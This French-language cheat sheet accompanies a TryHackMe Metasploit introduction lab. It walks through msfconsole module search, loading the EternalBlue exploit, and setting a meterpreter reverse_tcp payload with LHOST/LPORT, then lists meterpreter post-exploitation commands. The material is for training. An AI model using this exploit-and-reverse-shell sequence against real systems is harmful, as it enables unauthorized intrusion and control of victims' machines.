
# 🧨 Metasploit – Introduction (TryHackMe) Cheat Sheet

## 🔹 Qu’est-ce que Metasploit ?
Framework de **pentest** permettant de :
- Scanner
- Exploiter des vulnérabilités
- Obtenir un accès (shell / meterpreter)
- Post-exploitation

---

## 🔹 Lancer Metasploit
```bash
msfconsole
```
```bash
msfconsole -q   # mode silencieux
```

---

## 🔹 Structure de Metasploit

| Type | Description |
|----|----|
| exploit | Code pour exploiter une vulnérabilité |
| payload | Code exécuté après exploitation |
| auxiliary | Scan, bruteforce, enumeration |
| post | Post-exploitation |
| encoder | Encodage de payload |
| nop | Instructions NOP |

---

## 🔹 Commandes de base

```bash
help
?
exit
clear
```

---

## 🔹 Rechercher un module
```bash
search <mot-clé>
```
Exemples :
```bash
search smb
search eternalblue
search type:exploit name:windows
```

---

## 🔹 Utiliser un module
```bash
use exploit/windows/smb/ms17_010_eternalblue
```

---

## 🔹 Afficher les options
```bash
show options
show payloads
show targets
show advanced
```

---

## 🔹 Configurer les options
```bash
set RHOSTS 10.10.10.10
set RPORT 445
set LHOST 10.9.0.1
set LPORT 4444
set PAYLOAD windows/x64/meterpreter/reverse_tcp
```

---

## 🔹 Vérifier la vulnérabilité
```bash
check
```

---

## 🔹 Lancer l’exploitation
```bash
run
exploit
exploit -j
```

---

## 🔹 Sessions
```bash
sessions
sessions -i <id>
```

---

## 🔹 Meterpreter – Commandes essentielles

```bash
sysinfo
getuid
pwd
ls
cd
ipconfig
ps
migrate <PID>
shell
background
```

---

## 🔹 Modules auxiliaires (scan)
```bash
use auxiliary/scanner/portscan/tcp
use auxiliary/scanner/smb/smb_version
run
```

---

## 🔹 Bonnes pratiques
- Toujours scanner avec Nmap avant
- Vérifier RHOSTS / LHOST
- Lire `info` avant exploitation
- Tester `check` si disponible

```bash
info
```

---

## 🔹 Résumé rapide
```text
msfconsole
search → use → show options
set RHOSTS / LHOST / PAYLOAD
check
exploit
sessions -i
```
